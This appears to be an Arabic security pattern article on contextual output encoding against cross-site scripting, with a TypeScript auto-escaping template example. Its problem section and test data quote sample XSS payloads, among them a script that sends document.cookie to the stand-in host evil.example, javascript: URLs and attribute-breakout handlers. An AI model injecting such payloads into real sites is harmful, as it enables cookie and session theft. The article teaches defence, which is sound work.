---
title: ترميز المخرجات
slug: ترميز-المخرجات
category: security
kind: pattern
summary: رمّز البيانات غير الموثوقة للسياق المحدد الذي تُكتب فيه (نص HTML، أو سمة، أو URL، أو JavaScript، أو CSS) لحظة إخراجها، حتى لا يستطيع المفسر أبدًا معاملتها إلا بيانات.
aliases:
  - ترميز المخرجات
  - ترميز المخرجات السياقي
  - تهريب المخرجات
  - التهريب التلقائي السياقي
  - Output Encoding
  - Contextual Output Encoding
  - Output Escaping
  - Contextual Auto-Escaping
tags:
  - xss
  - injection
  - owasp
  - web
related:
  - التحقق-من-المدخلات
  - الاستعلام-ذو-المعاملات
  - عرض-القالب
  - الدفاع-المتعمق
  - آمن-افتراضيًا
  - صندوق-الرمل
---
# ترميز المخرجات

## ملخص

يحوّل ترميز المخرجات البيانات غير الموثوقة إلى شكل سيعرضه المفسر المستقبِل (محلل HTML في المتصفح، أو محلل URL، أو محرك JavaScript) أو يخزنه نصًا حرفيًا ولن ينفذه كودًا أبدًا. يعتمد الترميز على سياق الإخراج المحدد، ويحدث عند نقطة الإخراج، لا حين تصل البيانات. وهو الدفاع الأساسي ضد [البرمجة عبر المواقع](https://en.wikipedia.org/wiki/Cross-site_scripting) (XSS) وتقنية عامة ضد الحقن في أي لغة نصية.

## أسماء أخرى

ترميز المخرجات السياقي (Contextual Output Encoding)، وتهريب المخرجات (Output Escaping)، والتهريب التلقائي السياقي (Contextual Auto-Escaping، حين يفعله محرك قوالب نيابة عنك).

## الغرض

إبقاء الحد بين الكود والبيانات سليمًا كلما بنيت نصًا لمفسر آخر، بتحويل كل قيمة غير موثوقة حتى لا تستطيع تغيير بنية المستند، أو الأمر، أو التعبير المضمنة فيه.

## المشكلة

خذ صفحة منتج في متجر تعرض مراجعات العملاء. لكل مراجعة اسم عرض، وتقييم بالنجوم، ومتن، ورابط اختياري إلى موقع المراجِع الخاص. يسلسل القالب الأول السلاسل النصية:

```typescript
const card = `<div class="review"><a href="${review.website}">${review.author}</a><p>${review.body}</p></div>`;
```

ينشر مراجِع متنًا يحتوي `<script>fetch('https://evil.example/?c='+document.cookie)</script>`. الآن يشغّل كل متسوق يفتح الصفحة سكربت المهاجم داخل أصلك، مع وصول إلى جلسته، وسلته، وأي صفحة يستطيع بلوغها. ويضبط مراجِع آخر موقعه على `javascript:alert(document.domain)`، الذي يعمل حين ينقر أحد على الاسم. ويستخدم ثالث اسم العرض `" onmouseover="stealCart()`، خارقًا السمة.

أول رد فعل للفريق إزالة وسوم `<script>` حين تُحفظ المراجعات. فينتقل المهاجمون إلى `<img src=x onerror=...>`. ثم يزيل الفريق الأقواس الزاوية، فيشتكي مراجِع من أن «I <3 this kettle» صارت «I 3 this kettle». وتغذي المراجعات نفسها أيضًا واجهة JSON برمجية، وملخص بريد إلكتروني، وتصدير CSV، ولكلٍّ منها محارف خطرة مختلفة. ولا تستطيع التصفية عند الإدخال معرفة كل الأماكن التي ستذهب إليها البيانات.

## السياق والقوى المؤثرة

- **تتشارك البيانات والكود قناة واحدة.** HTML، وSQL، وأوامر الصدفة، وعناوين URL كلها نصوص تُعلَّم البنية فيها بمحارف خاصة. وأي قيمة تحتوي تلك المحارف تستطيع تغيير البنية.
- **يعتمد الخطر على السياق.** علامة الاقتباس المزدوجة غير ضارة في نص HTML وقاتلة داخل سمة بين علامتي اقتباس مزدوجتين. والنقطتان غير ضارتين في مسار وخطرتان في بداية URL.
- **تذهب قيمة واحدة إلى مخرجات كثيرة.** ينتهي متن المراجعة نفسه في HTML، وJSON، والبريد الإلكتروني، وCSV. ولا يعرف قواعد كل مخرج إلا الكود الذي يكتبه.
- **تحتوي البيانات المشروعة محارف خاصة.** للأسماء فواصل عليا، وللمراجعات علامات عطف وأقواس زاوية، ويجب أن تحافظ عليها.
- **ينسى المطورون.** الدفاع الذي يعتمد على تذكر استدعاء دالة عند كل إقحام سيُتخطى في النهاية.
- **يجب أن تسمح بعض المخرجات بالترميز التخطيطي.** ينتج محرر النص المنسق HTML عمدًا، وترميزه سيكسره.

## الحل

عند النقطة التي تُكتب فيها بيانات غير موثوقة في مخرج منظم، طبّق المرمِّز الخاص بذلك السياق بالضبط. يستبدل المرمِّز المحارف ذات المعنى في السياق بتمثيل خامل: يصبح `<` `&lt;` في HTML، وتصبح المسافة `%20` في مكوّن URL، وتصبح علامة الاقتباس المزدوجة `\u0022` في سلسلة JavaScript. ويفك المفسر التمثيل عائدًا إلى المحرف الأصلي ويعامله بيانات.

سياقات HTML الرئيسية، باتباع ورقة غش منع XSS من OWASP، هي:

- **نص متن HTML**: رمّز `& < > " '` [مراجع كيانات محارف](https://en.wikipedia.org/wiki/Character_encodings_in_HTML).
- **قيم سمات HTML المقتبسة**: المجموعة نفسها، واقتبس السمة دائمًا.
- **مكوّنات URL** (قيمة معامل استعلام): [رمّز بالنسبة المئوية](https://en.wikipedia.org/wiki/Percent-encoding) بـ`encodeURIComponent`. ويحتاج URL كامل من مستخدم أيضًا فحص مخططه مقابل قائمة سماح (`https:`، `mailto:`)، لأن الترميز لا يجعل `javascript:` آمنًا.
- **بيانات JavaScript**: سلسلها إلى JSON وهرّب `<`، و`>`، و`&`، وفاصلي الأسطر U+2028 وU+2029، ثم اقرأها من كتلة `<script type="application/json">` غير قابلة للتنفيذ.
- **CSS**: تجنب وضع بيانات غير موثوقة في سياقات الأنماط؛ وحين لا مفر، استخدم قائمة سماح صارمة للقيم.

بعض السياقات ليست آمنة أبدًا للبيانات غير الموثوقة مهما رمّزتها: داخل متن `<script>` كودًا، وفي سمات معالجات الأحداث، وفي أسماء الوسوم أو السمات، وفي تعليقات HTML. أزلها بالتصميم.

المشاركون:

- **القيمة غير الموثوقة**: أي شيء لم ينشأ ثابتًا في كودك، بما في ذلك البيانات من قاعدة بياناتك أنت.
- **سياق الإخراج**: الموضع النحوي حيث تهبط القيمة.
- **المرمِّز**: دالة خاصة بذلك السياق.
- **العارض**: القالب أو الباني الذي يعرف سياق كل قيمة ويطبق المرمِّز المطابق، ومثاليًا تلقائيًا.

ترميز المخرجات قريب لـ[الاستعلام ذو المعاملات](../الاستعلام-ذو-المعاملات/). كلاهما يمنع البيانات من أن تصبح كودًا. يرسل الاستعلام ذو المعاملات البيانات على قناة منفصلة فلا يلزم ترميز؛ وترميز المخرجات ما تفعله حين لا توجد قناة منفصلة، لأن صيغة الإخراج سلسلة واحدة. ويختلف أيضًا عن [التحقق من المدخلات](../التحقق-من-المدخلات/)، الذي يقرر أي البيانات تقبل، وعن تعقيم HTML، الذي يبقي بعض الترميز التخطيطي عمدًا ويزيل الباقي.

## البنية

```mermaid
flowchart LR
    DB[(Reviews DB)] -- raw text --> R[Renderer]
    R -- text context --> E1[HTML text encoder]
    R -- attribute context --> E2[Attribute encoder]
    R -- URL context --> E3[Scheme check and URL encoder]
    R -- script data --> E4[JSON serializer with escaping]
    E1 --> Page[HTML page]
    E2 --> Page
    E3 --> Page
    E4 --> Page
    DB -- raw text --> API[JSON API serializer]
    DB -- raw text --> CSV[CSV exporter with formula escaping]
```

تخزن قاعدة البيانات النص الأصلي دون تغيير. ويطبق كل مسار إخراج ترميزه الخاص أثناء الكتابة. يختار عارض HTML مرمِّزًا لكل إقحام، وتعتمد واجهة JSON البرمجية على مسلسِلها، ويحترس مصدِّر CSV من حقن صيغ جداول البيانات. ولا يفترض أي مسار أن آخر جعل البيانات آمنة أصلًا.

## مثال

أكثر المقاربات أمانًا آلية قوالب ترمّز افتراضيًا، فيكون النسيان مستحيلًا والانسحاب مرئيًا. يعامل هذا القالب الموسوم بلغة TypeScript كل قيمة مُقحمة نصًا غير موثوق ما لم تكن أصلًا قيمة `SafeHtml` أنتجتها الوحدة نفسها.

```typescript
const SAFE = Symbol("SafeHtml");

export interface SafeHtml { readonly [SAFE]: true; readonly value: string }

const trusted = (value: string): SafeHtml => ({ [SAFE]: true, value });
const isSafe = (v: unknown): v is SafeHtml => typeof v === "object" && v !== null && SAFE in v;

const HTML_ESCAPES: Record<string, string> = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };

export function encodeHtml(text: string): string {
  return text.replace(/[&<>"']/g, (ch) => HTML_ESCAPES[ch]!);
}

type Interpolation = string | number | SafeHtml | readonly SafeHtml[] | null | undefined;

export function html(strings: TemplateStringsArray, ...values: Interpolation[]): SafeHtml {
  let out = strings[0]!;
  values.forEach((v, i) => {
    if (Array.isArray(v)) out += v.map((item: SafeHtml) => item.value).join("");
    else if (isSafe(v)) out += v.value;
    else if (v !== null && v !== undefined) out += encodeHtml(String(v));
    out += strings[i + 1]!;
  });
  return trusted(out);
}

// URLs from users: allowlist the scheme, then encode for the attribute.
export function safeUrl(raw: string, fallback = "#"): string {
  try {
    const url = new URL(raw);
    return url.protocol === "https:" || url.protocol === "http:" ? url.href : fallback;
  } catch {
    return fallback;
  }
}

// Data for client-side scripts: JSON in a non-executable block, with HTML-significant characters escaped.
export function jsonScript(id: string, data: unknown): SafeHtml {
  const json = JSON.stringify(data)
    .replace(/</g, "\\u003c").replace(/>/g, "\\u003e").replace(/&/g, "\\u0026")
    .replace(/\u2028/g, "\\u2028").replace(/\u2029/g, "\\u2029");
  return trusted(`<script type="application/json" id="${encodeHtml(id)}">${json}</script>`);
}
```

صفحة المراجعات الآن تُقرأ كقوالب عادية. تُرمّز كل قيمة ما لم يمرر مبرمج `SafeHtml` عمدًا، والطريقة الوحيدة للحصول على واحدة عبر `html` أو `jsonScript`. ويبقى URL الذي تعيده `safeUrl` سلسلة عادية، فترمّزه `html` للسمة أيضًا.

```typescript
interface Review { id: string; author: string; rating: 1 | 2 | 3 | 4 | 5; body: string; website?: string }

function reviewCard(r: Review): SafeHtml {
  const name = r.website
    ? html`<a href="${safeUrl(r.website)}" rel="nofollow ugc noopener">${r.author}</a>`
    : html`<span>${r.author}</span>`;
  return html`<article class="review" data-review-id="${r.id}">
    <header>${name} rated it ${r.rating} of 5</header>
    <p>${r.body}</p>
  </article>`;
}

function reviewsSection(productSku: string, reviews: Review[]): string {
  return html`<section aria-label="Reviews for ${productSku}">
    ${reviews.map(reviewCard)}
    ${jsonScript("review-data", { sku: productSku, count: reviews.length })}
  </section>`.value;
}

const page = reviewsSection("KETTLE-01", [
  { id: "r1", author: "Dana O'Neil", rating: 5, body: "I <3 this kettle & so does my cat", website: "https://dana.example" },
  { id: "r2", author: "\" onmouseover=\"stealCart()", rating: 1, body: "<img src=x onerror=alert(1)>", website: "javascript:alert(1)" },
]);
// The second review renders as harmless visible text, and its link points to "#".
```

على العميل، اقرأ JSON بـ`JSON.parse(document.getElementById("review-data")!.textContent!)` وأدرج النص بـ`textContent`، لا `innerHTML` أبدًا. وواجهات DOM البرمجية مثل `textContent` و`setAttribute` (للسمات العادية غير URL) مصارف آمنة لا تحتاج ترميزًا يدويًا.

## متى تستخدمه

- كلما بنيت HTML، أو XML، أو عناوين URL، أو CSS، أو JavaScript تتضمن أي قيمة غير مكتوبة حرفيًا في كودك المصدري.
- عند عرض البيانات من قاعدة بياناتك أنت. جاءت البيانات المخزنة من المستخدمين في وقت ما، وXSS المخزّن أشد الأنواع ضررًا.
- عند توليد رسائل البريد الإلكتروني، أو ملفات PDF من HTML، أو Markdown، أو مرشّحات LDAP، أو ملفات CSV، أو أسطر سجل ستحللها أداة أخرى.
- عند اختيار محرك قوالب أو إطار واجهة مستخدم. اختر واحدًا يرمّز افتراضيًا ويجعل الإخراج الخام لافتًا.
- حين تنتقل قيمة من سياق إلى آخر، مثل URL مضمن داخل سمة، ما يحتاج ترميزًا متعدد الطبقات بالترتيب الصحيح.

## متى لا تستخدمه

- لـSQL. استخدم [الاستعلام ذو المعاملات](../الاستعلام-ذو-المعاملات/)؛ فتهريب سلاسل SQL يدويًا هش ويعتمد على مجموعة محارف قاعدة البيانات وإعداداتها.
- لأوامر الصدفة حيث تستطيع تجنب الصدفة. مرر مصفوفة معاملات إلى واجهة العمليات البرمجية بدلًا من تهريب سلسلة أمر.
- وقت الإدخال. الترميز عند الدخول يفسد البيانات المخزنة، ويرمّز لسياق واحد بينما تذهب البيانات إلى سياقات كثيرة، ويقود إلى ترميز مزدوج (`&amp;amp;`).
- لـHTML منسق يقدمه المستخدم وتنوي عرضه HTML. استخدم معقِّم HTML يحلل الترميز ولا يبقي إلا العناصر والسمات المسموحة، أو اعرضه في [صندوق الرمل](../صندوق-الرمل/) مثل إطار iframe معزول.
- في الأماكن حيث يعامل DOM أو إطار القيم نصًا أصلًا (`textContent`، وأبناء النص في JSX لدى React). الترميز مجددًا ينتج رموز كيانات مرئية.

## المفاضلات

| المزايا | العيوب |
| --- | --- |
| يحيّد الحقن عند النقطة الوحيدة التي تعرف السياق | لكل سياق قواعده، واختيار المرمِّز الخاطئ علة صامتة |
| يحفظ البيانات الأصلية بالضبط في التخزين | يجب أن يطبقه كل مسار إخراج؛ ومسار واحد منسي ثغرة |
| تجعل قوالب التهريب التلقائي المسار الآمن الافتراضي | يُفرط في استخدام منافذ الإخراج الخام للراحة |
| يعمل للبيانات من أي مصدر، بما في ذلك قاعدة بياناتك أنت | السياقات المتداخلة (URL في سمة في سكربت) يسهل الخطأ فيها |
| رخيص وقت التشغيل | لا يساعد مع الترميز التخطيطي المسموح عمدًا؛ والتعقيم أداة مختلفة |

التوتر المحوري بين الراحة والصحة لحظة الإخراج. الترميز اليدوي مرن ويفشل أول مرة ينسى فيها أحد. والترميز التلقائي السياقي آمن افتراضيًا ومحبط أحيانًا حين تحتاج إخراجًا خامًا. فضّل النوع التلقائي، واجعل منفذ الهروب صاخبًا (تسميه React `dangerouslySetInnerHTML` لسبب)، وراجع كل استخدام له.

## ملاحظات التنفيذ

- **فضّل التهريب التلقائي السياقي.** المحركات التي تحلل القالب وتستنتج سياق كل إقحام (`html/template` في Go، وClosure Templates من Google) تلتقط أخطاء يفوّتها مرمِّز HTML واحد.
- **اقتبس السمات دائمًا.** يمكن كسر قيم السمات غير المقتبسة بمسافة، لا يهرّبها مرمِّز الكيانات للسمات المقتبسة.
- **تحقّق من مخططات URL.** تُرمّز `encodeURIComponent` مكوّنًا؛ ولا تفعل شيئًا لإيقاف URL `javascript:`. حلّل URL واسمح بالمخططات بقائمة سماح.
- **رمّز مرة واحدة بالضبط.** أبقِ البيانات خامًا في التخزين ورمّز عند الإخراج. وإن رأيت `&amp;amp;`، فقد رمّز أحدهم مرتين.
- **انتبه لـCSV.** القيم التي تبدأ بـ`=` أو `+` أو `-` أو `@` قد تعمل صيغ جداول بيانات. اسبقها بعلامة اقتباس مفردة أو حيّدها بطريقة أخرى في التصديرات.
- **أضف حماية احتياطية في المتصفح.** تحد [سياسة أمن المحتوى](https://en.wikipedia.org/wiki/Content_Security_Policy) الصارمة وواجهة Trusted Types البرمجية الضرر حين يُفوّت الترميز. إنهما طبقة ثانية، لا بديل.
- **اختبر ببيانات عدائية.** احتفظ بمجموعة سلاسل بغيضة (علامات اقتباس، وأقواس زاوية، وعناوين `javascript:`، وU+2028) واعرض كل قالب بها في الاختبارات.

## استخدامات معروفة

- تعامل React وAngular وVue وSvelte القيم المُقحمة نصًا افتراضيًا وتتطلب واجهة برمجية صريحة ذات اسم لافت لإدراج HTML خام.
- تجري حزمة `html/template` في Go تهريبًا تلقائيًا سياقيًا، مختارة ترميز HTML، أو السمة، أو URL، أو JavaScript، أو CSS لكل إقحام.
- تهرّب Jinja2 (حين يُفعّل التهريب التلقائي، كما يفعل Flask لقوالب HTML)، وTwig، وERB في Ruby on Rails، وRazor في ASP.NET Core المخرجات افتراضيًا.
- يوفر مشروع OWASP Java Encoder مرمِّزات خاصة بالسياق لتطبيقات Java.
- تنفذ المتصفحات المبنية على Chromium واجهة Trusted Types، التي تجعل مصارف DOM الخطرة مثل `innerHTML` ترفض السلاسل العادية حين تُفرض السياسة.

## أنماط ذات صلة

- [التحقق من المدخلات](../التحقق-من-المدخلات/): يضيّق ما يدخل؛ ويحيّد ترميز المخرجات ما يخرج. تحتاج الاثنين، ولا يحل أحدهما محل الآخر.
- [الاستعلام ذو المعاملات](../الاستعلام-ذو-المعاملات/): الهدف نفسه لقواعد البيانات، متحقق بقناة بيانات منفصلة بدلًا من الترميز.
- [عرض القالب](../عرض-القالب/): نمط العرض حيث ينتمي التهريب التلقائي.
- [آمن افتراضيًا](../آمن-افتراضيًا/): قوالب التهريب التلقائي الحالة النموذجية.
- [الدفاع المتعمق](../الدفاع-المتعمق/): اقرن الترميز بسياسة أمن المحتوى وملفات تعريف الارتباط HTTP-only.
- [صندوق الرمل](../صندوق-الرمل/): البديل حين يجب أن تعرض ترميزًا تخطيطيًا غير موثوق بصفته ترميزًا.

## المراجع وقراءات إضافية

- OWASP Cheat Sheet Series، «Cross Site Scripting Prevention Cheat Sheet». <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
- OWASP Cheat Sheet Series، «DOM based XSS Prevention Cheat Sheet». <https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html>
- MITRE، «CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')». <https://cwe.mitre.org/data/definitions/79.html>
- MITRE، «CWE-116: Improper Encoding or Escaping of Output». <https://cwe.mitre.org/data/definitions/116.html>
- MDN Web Docs، «Trusted Types API». <https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API>
- MDN Web Docs، «Content-Security-Policy». <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy>
- Tim Berners-Lee وRoy Fielding وLarry Masinter، «Uniform Resource Identifier (URI): Generic Syntax»، RFC 3986، 2005. <https://www.rfc-editor.org/rfc/rfc3986>
- Michal Zalewski، *The Tangled Web: A Guide to Securing Modern Web Applications*، No Starch Press، 2011.
- ويكيبيديا، «Cross-site scripting». <https://en.wikipedia.org/wiki/Cross-site_scripting>
